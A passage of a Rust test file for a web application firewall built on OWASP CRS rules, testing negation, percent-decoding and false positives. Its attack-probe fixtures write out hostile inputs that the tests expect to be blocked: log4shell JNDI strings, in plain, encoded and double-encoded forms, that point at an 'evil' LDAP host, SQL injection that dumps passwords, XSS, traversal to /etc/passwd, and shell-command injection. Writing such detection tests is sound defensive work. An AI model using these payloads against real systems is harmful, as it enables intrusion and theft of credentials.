    name: off-domain referer
    category: test
    severity: critical
    paranoia: 1
    field: header_referer
    operator: regex
    value: '^https?://([^/]*)/'
    capture: true
    chain:
      - field: tx:1
        operator: ends_with
        value: '%{request_headers.host}'
        negate: true
    action: block
"#;
        let checker = OWASPCheck::from_yaml(yaml);
        assert_eq!(checker.rule_count(), 1);

        let off_domain = probe(
            "GET",
            "/",
            "",
            &[("referer", "https://evil.test/a"), ("host", "example.com")],
            "",
            1,
        );
        assert!(checker.check(&off_domain).is_some(), "off-domain referer fires");

        let same_domain = probe(
            "GET",
            "/",
            "",
            &[("referer", "https://example.com/a"), ("host", "example.com")],
            "",
            1,
        );
        assert!(checker.check(&same_domain).is_none(), "same-origin referer is fine");

        let no_host = probe("GET", "/", "", &[("referer", "https://example.com/a")], "", 1);
        assert!(
            checker.check(&no_host).is_none(),
            "an unexpandable macro must not satisfy a negated condition"
        );
    }

    /// The same three-state guarantee at the **head** of a rule, which is where
    /// negation now arrives from the converter.
    ///
    /// [`Condition::matches_any`] is a separate code path from
    /// [`Condition::advance`], so "an unexpandable `%{...}` is not a match" has
    /// to be pinned on both. A head that reads `!@endsWith
    /// %{request_headers.host}` on a request carrying no `Host` would otherwise
    /// hold for every value of the surface and block the request outright —
    /// [`Outcome::Unresolvable`] exists precisely so `NoMatch` and "could not be
    /// compared" are not the same answer under `negate`.
    #[test]
    fn a_negated_head_never_fires_on_an_unexpandable_macro() {
        let yaml = r#"
version: "1.0"
rules:
  - id: TEST-NEG-HEAD
    name: referer is off-host
    category: test
    severity: critical
    paranoia: 1
    field: header_referer
    operator: ends_with
    value: '%{request_headers.host}'
    negate: true
    action: block
"#;
        let checker = OWASPCheck::from_yaml(yaml);
        assert_eq!(checker.rule_count(), 1);

        let off_host = probe(
            "GET",
            "/",
            "",
            &[("referer", "https://evil.test"), ("host", "example.com")],
            "",
            1,
        );
        assert!(checker.check(&off_host).is_some(), "an off-host referer still fires");

        let same_host = probe(
            "GET",
            "/",
            "",
            &[("referer", "https://example.com"), ("host", "example.com")],
            "",
            1,
        );
        assert!(checker.check(&same_host).is_none(), "a same-host referer is fine");

        let no_host = probe("GET", "/", "", &[("referer", "https://example.com")], "", 1);
        assert!(
            checker.check(&no_host).is_none(),
            "an unexpandable macro must not satisfy a negated HEAD condition"
        );
    }

    /// A negated head reads nothing at all when the request does not carry the
    /// variable, which is what keeps `!@rx` rules off ordinary traffic.
    ///
    /// `ModSecurity` does not evaluate a rule whose target is absent, so
    /// CRS-920470 ("Illegal Content-Type header") says nothing about a request
    /// that sends no `Content-Type`. Mapping "absent" onto an empty string
    /// instead would invert that: the empty string fails the media-type
    /// pattern, the negation would hold, and every GET a browser makes would
    /// score a CRITICAL. The scalar accessor returning `None` is what makes
    /// this structural rather than incidental.
    #[test]
    fn a_negated_head_reads_nothing_when_the_header_is_absent() {
        // The content-type policy (CRS-920420) switched off, so the media types
        // below are judged by CRS-920470's grammar alone; several of them are
        // off the shipped policy list.
        let checker = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig {
            allowed_request_content_types: vec![content_type_policy::ANY_MEDIA_TYPE.to_owned()],
            ..OwaspConfig::default()
        });
        let hit = |headers: &[(&str, &str)]| {
            // A body each media type can carry. The multipart one is a real
            // envelope: `a=1` under a multipart type holds no part, which is a
            // strict multipart error refused before CRS-920470 is reached.
            let multipart = headers.iter().any(|(_, value)| value.starts_with("multipart/"));
            let body = if multipart {
                "------WebKitFormBoundaryB1oJ2Kd9x\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\n1\r\n\
                 ------WebKitFormBoundaryB1oJ2Kd9x--\r\n"
            } else {
                "a=1"
            };
            checker
                .check(&probe("POST", "/upload", "", headers, body, 1))
                .map(|d| d.detail)
        };

        // Nothing to test — CRS-920470 cannot reach this request.
        assert_eq!(hit(&[]), None, "a request with no Content-Type is not judged");

        // The media types real clients send, none of which may be flagged.
        for legal in [
            "application/x-www-form-urlencoded",
            "application/json",
            "application/json; charset=utf-8",
            "application/json;charset=UTF-8",
            "text/html; charset=ISO-8859-1",
            "multipart/form-data; boundary=----WebKitFormBoundaryB1oJ2Kd9x",
            "application/vnd.api+json",
            "image/svg+xml",
            "application/grpc-web+proto",
            "text/plain",
        ] {
            assert_eq!(hit(&[("content-type", legal)]), None, "{legal} is a legal media type");
        }

        // And what the rule is actually for: a header that is not a media type.
        for illegal in ["application/json, text/html", "*/*; q=0.5\r\nX-Injected: 1"] {
            let detail = hit(&[("content-type", illegal)]).unwrap_or_default();
            assert!(detail.contains("920470"), "{illegal} must be flagged, got {detail:?}");
        }
    }

    /// `count_header_<name>` is a presence test, and only `0`/`1` targets are
    /// accepted — anything else could never be reached.
    #[test]
    fn header_count_is_presence_only() {
        let yaml = |value: &str| {
            format!(
                "version: \"1.0\"\nrules:\n  - id: TEST-COUNT\n    name: t\n    category: test\n    \
                 severity: critical\n    paranoia: 1\n    field: count_header_referer\n    \
                 operator: equals\n    value: '{value}'\n    action: block\n"
            )
        };
        let checker = OWASPCheck::from_yaml(&yaml("0"));
        assert_eq!(checker.rule_count(), 1);
        assert!(checker.check(&probe("GET", "/", "", &[], "", 1)).is_some(), "absent");
        assert!(
            checker
                .check(&probe("GET", "/", "", &[("referer", "http://x/")], "", 1))
                .is_none(),
            "present"
        );

        let unreachable = OWASPCheck::from_yaml(&yaml("2"));
        assert_eq!(unreachable.rule_count(), 0, "a count of 2 is not reachable");
        assert_eq!(unreachable.load_summary().count(RejectCategory::InvalidValue), 1);

        // Only headers the engine can read may be counted.
        let unknown = OWASPCheck::from_yaml(&single_rule_yaml("count_header_accept", "equals", "'0'"));
        assert_eq!(unknown.rule_count(), 0);
        assert_eq!(unknown.load_summary().rejected_field_count(), 1);
    }

    /// A chain condition the engine cannot compile drops the whole rule and
    /// says which link failed — it never degrades to "run what compiled".
    #[test]
    fn unusable_chain_condition_rejects_the_whole_rule() {
        let rule = |link: &str| {
            format!(
                "version: \"1.0\"\nrules:\n  - id: TEST-BAD-CHAIN\n    name: t\n    category: test\n    \
                 severity: critical\n    paranoia: 1\n    field: query\n    operator: contains\n    \
                 value: alpha\n    chain:\n{link}    action: block\n"
            )
        };

        // Unsupported field in a link.
        let bad_field = OWASPCheck::from_yaml(&rule(
            "      - field: response_headers\n        operator: contains\n        value: x\n",
        ));
        assert_eq!(bad_field.rule_count(), 0);
        assert_eq!(bad_field.load_summary().count(RejectCategory::Chain), 1);

        // Unsupported operator in a link.
        let bad_op = OWASPCheck::from_yaml(&rule(
            "      - field: query\n        operator: verify_cc\n        value: x\n",
        ));
        assert_eq!(bad_op.rule_count(), 0);
        assert_eq!(bad_op.load_summary().count(RejectCategory::Chain), 1);
        assert_eq!(
            bad_op.load_summary().rejected_operator_count(),
            0,
            "a chain failure is reported as a chain failure"
        );

        // `tx:1` with nothing capturing before it can never match.
        let unbound = OWASPCheck::from_yaml(&rule(
            "      - field: tx:1\n        operator: contains\n        value: x\n",
        ));
        assert_eq!(unbound.rule_count(), 0);
        assert!(matches!(
            unbound.load_summary().rejected.first().map(|r| &r.reason),
            Some(RejectReason::UnresolvedCapture { index: 1, .. })
        ));

        // `%{TX.3}` with nothing capturing before it, likewise.
        let unbound_macro = OWASPCheck::from_yaml(&rule(
            "      - field: query\n        operator: equals\n        value: '%{TX.3}'\n",
        ));
        assert_eq!(unbound_macro.rule_count(), 0);
        assert_eq!(unbound_macro.load_summary().count(RejectCategory::Chain), 1);

        // `capture` on a non-regex operator promises bindings it cannot make.
        let bad_capture = OWASPCheck::from_yaml(
            "version: \"1.0\"\nrules:\n  - id: TEST-BAD-CAPTURE\n    name: t\n    category: test\n    \
             severity: critical\n    paranoia: 1\n    field: query\n    operator: contains\n    \
             value: alpha\n    capture: true\n    action: block\n",
        );
        assert_eq!(bad_capture.rule_count(), 0);
        assert!(matches!(
            bad_capture.load_summary().rejected.first().map(|r| &r.reason),
            Some(RejectReason::CaptureWithoutRegex { .. })
        ));

        // An unexpandable macro is rejected rather than compared literally.
        let bad_macro = OWASPCheck::from_yaml(&single_rule_yaml("query", "equals", "'%{tx.crs_setup_version}'"));
        assert_eq!(bad_macro.rule_count(), 0);
        assert_eq!(bad_macro.load_summary().count(RejectCategory::InvalidValue), 1);
    }

    /// The head pseudo-fields are chain-only: a rule whose *head* reads
    /// `matched_value` or `tx:N` has nothing to read from.
    #[test]
    fn chain_pseudo_fields_are_not_valid_as_a_head() {
        for field in ["matched_value", "tx:0"] {
            let checker = OWASPCheck::from_yaml(&single_rule_yaml(field, "contains", "x"));
            assert_eq!(checker.rule_count(), 0, "{field} must not be a head field");
            assert_eq!(checker.load_summary().rejected_field_count(), 1);
        }
    }

    /// `negate` is per-value: the condition holds when *some* value fails the
    /// matcher, which is what `ModSecurity` `!@op` means on a collection.
    #[test]
    fn negate_holds_when_a_value_fails_the_matcher() {
        let checker = OWASPCheck::from_yaml(
            "version: \"1.0\"\nrules:\n  - id: TEST-NEG\n    name: t\n    category: test\n    \
             severity: critical\n    paranoia: 1\n    field: path\n    operator: ends_with\n    \
             value: .pdf\n    negate: true\n    action: block\n",
        );
        assert_eq!(checker.rule_count(), 1);
        assert!(checker.check(&make_ctx("GET", "/a/b.png", 0)).is_some());
        assert!(checker.check(&make_ctx("GET", "/a/b.pdf", 0)).is_none());
    }

    // ── Surface-scoped percent-decoding ──────────────────────────────────────
    //
    // ModSecurity hands CRS an already-decoded `ARGS` / `REQUEST_COOKIES` /
    // `REQUEST_FILENAME`, so every pattern operator has to see the decoded
    // forms of those surfaces or the whole rule set is bypassed by sending the
    // payload percent-encoded.  `REQUEST_HEADERS` is the exception upstream
    // leaves raw, and these tests pin both halves of that split.

    /// One end-to-end request shape, benign or hostile.
    struct Probe {
        label: &'static str,
        method: &'static str,
        path: &'static str,
        query: &'static str,
        body: &'static str,
        headers: &'static [(&'static str, &'static str)],
    }

    const BROWSER: &[(&str, &str)] = &[
        (
            "user-agent",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
        ),
        (
            "accept",
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        ),
        ("accept-language", "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7"),
        ("accept-encoding", "gzip, deflate, br"),
        ("host", "shop.example.com"),
    ];

    const FORM_POST: &[(&str, &str)] = &[
        ("content-type", "application/x-www-form-urlencoded"),
        ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
        ("host", "shop.example.com"),
    ];

    fn probe_ctx(p: &Probe, paranoia: u8) -> RequestCtx {
        let mut ctx = make_ctx(p.method, p.path, p.body.len() as u64);
        ctx.query = p.query.into();
        ctx.body_preview = Bytes::copy_from_slice(p.body.as_bytes());
        for (name, value) in p.headers {
            ctx.headers.insert((*name).to_owned(), (*value).to_owned());
        }
        let dc = DefenseConfig {
            owasp_set: true,
            owasp_paranoia: paranoia,
            ..DefenseConfig::default()
        };
        ctx.host_config = Arc::new(HostConfig {
            code: "test".into(),
            host: "shop.example.com".into(),
            defense_config: dc,
            ..HostConfig::default()
        });
        ctx
    }

    /// The rule id `checker` blocks `p` with, or `None`.
    fn verdict(checker: &OWASPCheck, p: &Probe, paranoia: u8) -> Option<String> {
        checker.check(&probe_ctx(p, paranoia)).and_then(|d| d.rule_id)
    }

    /// Ordinary traffic, every shape that carries a `%` or a `+` for entirely
    /// innocent reasons.
    fn benign_probes() -> &'static [Probe] {
        const JSON_POST: &[(&str, &str)] = &[
            ("content-type", "application/json"),
            ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
            ("host", "shop.example.com"),
        ];
        const REFERER_AND_COOKIE: &[(&str, &str)] = &[
            ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
            (
                "referer",
                "https://www.google.com/search?q=%E4%B8%AD%E6%96%87+%E5%95%86%E5%93%81&oq=a%2Bb",
            ),
            (
                "cookie",
                "sid=8f3a%2Fb1d%3D%3D; lang=zh%2DCN; cart=%7B%22id%22%3A12%7D; _ga=GA1.2.1.1",
            ),
            ("host", "shop.example.com"),
        ];
        const MULTIPART: &[(&str, &str)] = &[
            (
                "content-type",
                "multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW",
            ),
            ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
            ("host", "shop.example.com"),
        ];

        &[
            Probe {
                label: "browser page view",
                method: "GET",
                path: "/products/shoes",
                query: "",
                body: "",
                headers: BROWSER,
            },
            Probe {
                label: "urlencoded form POST (CJK, space, ampersand)",
                method: "POST",
                path: "/account/profile",
                query: "",
                body: "name=%E5%BC%A0%E4%B8%89&note=hello+world+%26+co&city=%E5%8C%97%E4%BA%AC",
                headers: FORM_POST,
            },
            Probe {
                label: "JSON body with escapes and a percent sign",
                method: "POST",
                path: "/api/v1/orders",
                query: "",
                body: r#"{"note":"line1\nline2 \"quoted\" 50%","pct":"100%"}"#,
                headers: JSON_POST,
            },
            Probe {
                label: "encoded redirect_uri in the query",
                method: "GET",
                path: "/oauth/callback",
                query: "redirect=https%3A%2F%2Fexample.com%2Fpath%3Fa%3D1%26b%3D2&state=xyz",
                body: "",
                headers: BROWSER,
            },
            Probe {
                label: "escaped percent sign (q=100%25)",
                method: "GET",
                path: "/search",
                query: "q=100%25&sort=price",
                body: "",
                headers: BROWSER,
            },
            Probe {
                label: "bare, malformed percent (discount=50%)",
                method: "GET",
                path: "/deals",
                query: "discount=50%",
                body: "",
                headers: BROWSER,
            },
            Probe {
                label: "encoded Referer and Cookie",
                method: "GET",
                path: "/cart",
                query: "",
                body: "",
                headers: REFERER_AND_COOKIE,
            },
            Probe {
                label: "multipart upload",
                method: "POST",
                path: "/upload",
                query: "",
                body: "------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; \
                        name=\"file\"; filename=\"report 2026.pdf\"\r\nContent-Type: application/pdf\r\n\r\n%PDF-1.4 \
                        hello\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--\r\n",
                headers: MULTIPART,
            },
            Probe {
                label: "path with %20 and +",
                method: "GET",
                path: "/files/report%202026%20final+v2.pdf",
                query: "",
                body: "",
                headers: BROWSER,
            },
            Probe {
                label: "path with an escaped hash",
                method: "GET",
                path: "/docs/chapter%231.html",
                query: "",
                body: "",
                headers: BROWSER,
            },
            Probe {
                label: "encoded array indices in the query",
                method: "GET",
                path: "/api/items",
                query: "filter%5B0%5D%5Bfield%5D=name&filter%5B0%5D%5Bop%5D=eq",
                body: "",
                headers: BROWSER,
            },
            Probe {
                label: "encoded array index in the Referer",
                method: "GET",
                path: "/p/1",
                query: "",
                body: "",
                headers: &[
                    ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
                    ("referer", "https://shop.example.com/list/tags%5B0%5D/page%202"),
                    ("host", "shop.example.com"),
                ],
            },
            Probe {
                label: "search phrase using + as a space",
                method: "GET",
                path: "/search",
                query: "q=how+to+select+from+a+menu",
                body: "",
                headers: BROWSER,
            },
            Probe {
                label: "plus-addressed email in a form POST",
                method: "POST",
                path: "/subscribe",
                query: "",
                body: "email=user%2Btag%40example.com&msg=A%20%26%20B%20%3C%20C",
                headers: FORM_POST,
            },
            Probe {
                label: "ordinary cookies including a bare 1",
                method: "GET",
                path: "/",
                query: "",
                body: "",
                headers: &[
                    ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
                    ("cookie", "consent=1; sid=abc"),
                    ("host", "shop.example.com"),
                ],
            },
            Probe {
                label: "ranged PDF download",
                method: "GET",
                path: "/files/manual.pdf",
                query: "",
                body: "",
                headers: &[
                    ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
                    ("range", "bytes=0-1023"),
                    ("host", "shop.example.com"),
                ],
            },
            // ── Deployment shapes, not encoding shapes ───────────────────────
            //
            // Everything above probes a `%` or a `+`.  These probe the traffic
            // this proxy actually sits in front of: a load balancer that
            // appends its own address, and the non-browser clients that make up
            // most API traffic.  They are here because `rules/advanced/`'s SSRF
            // rules block all four (see
            // `advanced_rules_block_ordinary_internal_load_balancer_traffic`),
            // and the shipped CRS set must keep not doing that.
            Probe {
                label: "forwarded by an internal load balancer (RFC1918)",
                method: "GET",
                path: "/products/shoes",
                query: "",
                body: "",
                headers: &[
                    ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
                    ("x-forwarded-for", "203.0.113.9, 10.0.1.7"),
                    ("x-forwarded-proto", "https"),
                    ("host", "shop.example.com"),
                ],
            },
            Probe {
                label: "forwarded by a k8s ingress (loopback)",
                method: "GET",
                path: "/api/v1/ping",
                query: "",
                body: "",
                headers: &[
                    ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
                    ("x-forwarded-for", "127.0.0.1"),
                    ("x-real-ip", "192.168.1.20"),
                    ("host", "shop.example.com"),
                ],
            },
            Probe {
                label: "API client (curl)",
                method: "GET",
                path: "/api/v1/health",
                query: "",
                body: "",
                headers: &[
                    ("user-agent", "curl/8.5.0"),
                    ("accept", "*/*"),
                    ("host", "shop.example.com"),
                ],
            },
            Probe {
                label: "API client (python-requests) posting JSON",
                method: "POST",
                path: "/api/v1/events",
                query: "",
                body: r#"{"event":"page_view","ts":1699999999}"#,
                headers: &[
                    ("user-agent", "python-requests/2.31.0"),
                    ("content-type", "application/json"),
                    ("host", "shop.example.com"),
                ],
            },
            Probe {
                label: "search-engine crawler",
                method: "GET",
                path: "/products/shoes",
                query: "",
                body: "",
                headers: &[
                    (
                        "user-agent",
                        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
                    ),
                    ("host", "shop.example.com"),
                ],
            },
        ]
    }

    /// Attacks in both their plain and their percent-encoded spelling.  Before
    /// surface-scoped decoding the encoded column was a clean bypass of the 200+
    /// `regex` conditions the shipped CRS set is almost entirely made of.
    fn attack_probes() -> &'static [(Probe, Option<&'static str>)] {
        // Pinned rule ids only where the encoded form used to slip through
        // entirely; elsewhere any block is enough, because which rule wins
        // depends on file order.
        &[
            (
                Probe {
                    label: "log4shell, encoded",
                    method: "GET",
                    path: "/",
                    query: "x=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D",
                    body: "",
                    headers: BROWSER,
                },
                Some("CRS-944150"),
            ),
            (
                Probe {
                    label: "log4shell, plain",
                    method: "GET",
                    path: "/",
                    query: "x=${jndi:ldap://evil/a}",
                    body: "",
                    headers: BROWSER,
                },
                Some("CRS-944150"),
            ),
            (
                Probe {
                    label: "log4shell, double-encoded",
                    method: "GET",
                    path: "/",
                    query: "x=%2524%257Bjndi%253Aldap%253A%252F%252Fevil%252Fa%257D",
                    body: "",
                    headers: BROWSER,
                },
                Some("CRS-944150"),
            ),
            (
                Probe {
                    label: "PHP stream wrapper, encoded",
                    method: "GET",
                    path: "/index.php",
                    query: "page=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex",
                    body: "",
                    headers: BROWSER,
                },
                Some("CRS-933140"),
            ),
            (
                Probe {
                    label: "PHP stream wrapper, plain",
                    method: "GET",
                    path: "/index.php",
                    query: "page=php://filter/convert.base64-encode/resource=index",
                    body: "",
                    headers: BROWSER,
                },
                Some("CRS-933140"),
            ),
            (
                Probe {
                    label: "SQLi, encoded",
                    method: "GET",
                    path: "/item",
                    query: "id=1%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
            (
                Probe {
                    label: "SQLi, plain",
                    method: "GET",
                    path: "/item",
                    query: "id=1' UNION SELECT username,password FROM users--",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
            (
                Probe {
                    label: "SQLi in an encoded form body",
                    method: "POST",
                    path: "/login",
                    query: "",
                    body: "user=admin%27%20OR%20%271%27%3D%271&pass=x",
                    headers: FORM_POST,
                },
                None,
            ),
            (
                Probe {
                    label: "XSS, encoded",
                    method: "GET",
                    path: "/",
                    query: "q=%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
            (
                Probe {
                    label: "XSS, plain",
                    method: "GET",
                    path: "/",
                    query: "q=<script>alert(1)</script>",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
            (
                Probe {
                    label: "XSS in an encoded cookie",
                    method: "GET",
                    path: "/",
                    query: "",
                    body: "",
                    headers: &[
                        ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
                        ("cookie", "theme=%3Cscript%3Ealert%281%29%3C%2Fscript%3E"),
                        ("host", "shop.example.com"),
                    ],
                },
                None,
            ),
            (
                Probe {
                    label: "traversal, encoded path",
                    method: "GET",
                    path: "/static/%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                    query: "",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
            (
                Probe {
                    label: "traversal, plain path",
                    method: "GET",
                    path: "/static/../../etc/passwd",
                    query: "",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
            (
                Probe {
                    label: "traversal, encoded query",
                    method: "GET",
                    path: "/download",
                    query: "file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
            (
                Probe {
                    label: "shell command, encoded",
                    method: "GET",
                    path: "/ping",
                    query: "host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
            (
                Probe {
                    label: "shell command, plain",
                    method: "GET",
                    path: "/ping",
                    query: "host=127.0.0.1;cat /etc/passwd",
                    body: "",
                    headers: BROWSER,
                },
                None,
            ),
        ]
    }

    /// Every attack shape is blocked in *both* spellings.  The encoded column
    /// is the regression: `${jndi:` written `%24%7Bjndi%3A` reached the origin
    /// untouched while the identical plain payload was a 403.
    #[test]
    fn percent_encoded_attacks_are_blocked_like_their_plain_form() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        for (probe, pinned) in attack_probes() {
            let hit = verdict(&checker, probe, 1);
            assert!(hit.is_some(), "attack probe not blocked at paranoia 1: {}", probe.label);
            if let Some(expected) = pinned {
                assert_eq!(hit.as_deref(), Some(*expected), "wrong rule fired for {}", probe.label);
            }
        }
    }

    /// The other half of the same change: nothing ordinary started blocking.
    /// Every one of these carries a `%` or a `+` that a naive decode could turn
    /// into an attack-looking string.
    #[test]
    fn ordinary_traffic_carrying_percent_encoding_is_not_blocked() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        for probe in benign_probes() {
            assert_eq!(
                verdict(&checker, probe, 1),
                None,
                "false positive at the default paranoia level: {}",
                probe.label
            );
        }
    }

    /// Paranoia 2 is not the default and is not clean, but its verdicts are
    /// pinned so decoding work cannot quietly add to the list.
    ///
    /// Every entry is accounted for, and after per-parameter `ARGS` none of
    /// them is the "rule scoped to one `ARGS` member, run against a whole
    /// surface" defect any more:
    ///
    /// * **CRS-942200 on `q=how+to+select+from+a+menu`** is genuinely upstream:
    ///   the whole `select … from` pattern sits inside the single `q`
    ///   parameter, so per-parameter evaluation reproduces it exactly.
    /// * **CRS-942131 on the form POST** is new here and is also genuinely
    ///   upstream. `msg=A & B < C` is a `word < word` disequality inside one
    ///   parameter. It appears now only because `ARGS_POST` is finally read:
    ///   the argument-only rules used to be scoped to the query string alone,
    ///   so every one of them could be bypassed by moving the payload into a
    ///   POST body.
    ///
    /// The entry that *did* disappear is the one this change was for: "encoded
    /// array indices in the query" no longer trips CRS-932240, because the
    /// shell-expression pattern was matching across the `&` and `=` separators
    /// of neighbouring parameters.
    ///
    /// **CRS-932240 on the JSON body** and **CRS-932236 on the multipart
    /// upload** left the same way, one change later, and for one reason:
    /// neither rule names `REQUEST_BODY` upstream. Both reach a structured body
    /// only through `XML:/*`, which is empty unless the body *is* XML — so
    /// upstream never showed either of them a JSON document or a MIME envelope,
    /// and the shell-expression pattern that matched across the JSON / MIME
    /// framing was matching a surface this engine had invented. Both rules now
    /// read those bodies the way upstream does, as `ARGS` members produced by
    /// the JSON and multipart body processors, and no single member is a shell
    /// expression.
    ///
    /// The three CRS-920230 entries that used to be here are gone: `@rx
    /// %[0-9a-fA-F]{2}` under `t:none` means "an escape survived the parser",
    /// i.e. double encoding, and now that the query reaches the rule decoded it
    /// says exactly that instead of firing on every singly-encoded value.
    #[test]
    fn paranoia_2_false_positives_stay_at_the_recorded_baseline() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let expected: &[(&str, Option<&str>)] = &[
            ("encoded redirect_uri in the query", Some("CRS-931130")),
            ("search phrase using + as a space", Some("CRS-942200")),
            ("plus-addressed email in a form POST", Some("CRS-942131")),
        ];
        for probe in benign_probes() {
            let want = expected
                .iter()
                .find(|(label, _)| *label == probe.label)
                .and_then(|(_, id)| *id);
            assert_eq!(
                verdict(&checker, probe, 2).as_deref(),
                want,
                "paranoia 2 verdict changed for {}",
                probe.label
            );
        }
    }

    /// The pair of `@contains` rules that no operator-level or surface-level
    /// rule could ever satisfy at the same time.
    ///
    /// CRS-920610 reads `REQUEST_URI_RAW` under `t:none` and fires on a literal
    /// `#`; a *properly escaped* `%23` must stay legal.  CRS-941181 reads
    /// `ARGS` under `t:urlDecodeUni` and must catch `-->` however it is
    /// spelled.  Same operator, opposite requirements — only the rule's own
    /// surface and transformation chain can tell them apart, which is why
    /// `@contains` is no longer special-cased as "raw".
    #[test]
    fn contains_stays_raw_so_an_escaped_hash_is_not_a_raw_fragment() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let probe = |path: &'static str| Probe {
            label: "hash",
            method: "GET",
            path,
            query: "",
            body: "",
            headers: BROWSER,
        };
        assert_eq!(
            verdict(&checker, &probe("/docs/chapter%231.html"), 1),
            None,
            "an escaped hash is a legal URI, not a raw fragment"
        );
        assert_eq!(
            verdict(&checker, &probe("/docs/chapter#1.html"), 1).as_deref(),
            Some("CRS-920610"),
            "a raw fragment must still be caught"
        );
    }

    /// Header surfaces are matched verbatim, as upstream does.
    ///
    /// CRS-932131 hunts the shell construct `/name[index]` in `User-Agent` /
    /// `Referer`.  Any ordinary Referer holding `%5B0%5D` decodes into exactly
    /// that, so decoding the header would block it — while the plain payload
    /// the rule actually exists for still has to be caught.
    #[test]
    fn header_surfaces_are_matched_verbatim() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let with_referer = |referer: &'static str| Probe {
            label: "referer",
            method: "GET",
            path: "/p/1",
            query: "",
            body: "",
            headers: match referer {
                "escaped" => &[
                    ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
                    ("referer", "https://shop.example.com/list/tags%5B0%5D/page%202"),
                    ("host", "shop.example.com"),
                ],
                _ => &[
                    ("user-agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"),
                    ("referer", "https://shop.example.com/list/tags[0]/page 2"),
                    ("host", "shop.example.com"),
                ],
            },
        };
        assert_eq!(
            verdict(&checker, &with_referer("escaped"), 2),
            None,
            "an escaped Referer must not be decoded into a shell expression"
        );
        assert_eq!(
            verdict(&checker, &with_referer("raw"), 2).as_deref(),
            Some("CRS-932131"),
            "the raw shell expression must still be caught"
        );
    }

    /// `ModSecurity` `MATCHED_VARS` and `TX:N` hold the *transformed* value, so
    /// a chain link and a capture must both see the text the head actually
    /// matched — the decoded form, not the bytes off the wire.
    #[test]
    fn chain_links_and_captures_see_the_decoded_text() {
        let capture_rule = "version: \"1.0\"\nrules:\n  - id: TEST-DECODED-CAPTURE\n    name: t\n    \
             category: test\n    severity: critical\n    paranoia: 1\n    field: query\n    \
             operator: regex\n    value: 'alpha (\\w+)'\n    capture: true\n    chain:\n      \
             - field: tx:1\n        operator: equals\n        value: beta\n    action: block\n";
        let checker = OWASPCheck::from_yaml(capture_rule);
        assert_eq!(checker.rule_count(), 1);
        // `q=alpha beta`, percent-encoded. A capture taken from the raw query
        // would not exist at all, because the pattern does not match it.
        assert!(
            checker
                .check(&make_ctx_with_query("q=%61%6c%70%68%61%20beta"))
                .is_some(),
            "tx:1 must carry the capture from the decoded value"
        );

        let matched_rule = "version: \"1.0\"\nrules:\n  - id: TEST-DECODED-MATCHED\n    name: t\n    \
             category: test\n    severity: critical\n    paranoia: 1\n    field: query\n    \
             operator: regex\n    value: alpha\n    chain:\n      - field: matched_value\n        \
             operator: regex\n        value: '^q=alpha beta$'\n    action: block\n";
        let chained = OWASPCheck::from_yaml(matched_rule);
        assert_eq!(chained.rule_count(), 1);
        assert!(
            chained
                .check(&make_ctx_with_query("q=%61%6c%70%68%61%20beta"))
                .is_some(),
            "matched_value must carry the decoded text the head matched"
        );
    }

    /// The allow-list and numeric operators ignore encoding on purpose: a
    /// method token cannot legally carry `%`, `content_length` is an integer
    /// the engine itself renders, and decoding either could only widen what a
    /// deny-by-default comparison rejects.
    #[test]
    fn allowlist_and_numeric_operators_ignore_encoding() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        assert!(
            checker.check(&make_ctx("GET", "/", 0)).is_none(),
            "an allowed method stays allowed"
        );
        for spelled in ["FOOBAR", "%47%45%54", "GET%00"] {
            assert!(
                checker.check(&make_ctx(spelled, "/", 0)).is_some(),
                "{spelled} is not in the CRS-911100 allow-list and must be blocked"
            );
        }
        // CRS-920160: content_length over 10 MB. The value is `u64`-rendered,
        // so there is nothing to decode either way.
        assert!(checker.check(&make_ctx("GET", "/", 10_485_761)).is_some());
        assert!(checker.check(&make_ctx("GET", "/", 1024)).is_none());
    }

    /// The three defects that no surface-level or operator-level approximation
    /// could fix at the same time, now that each rule carries its own `t:`.
    ///
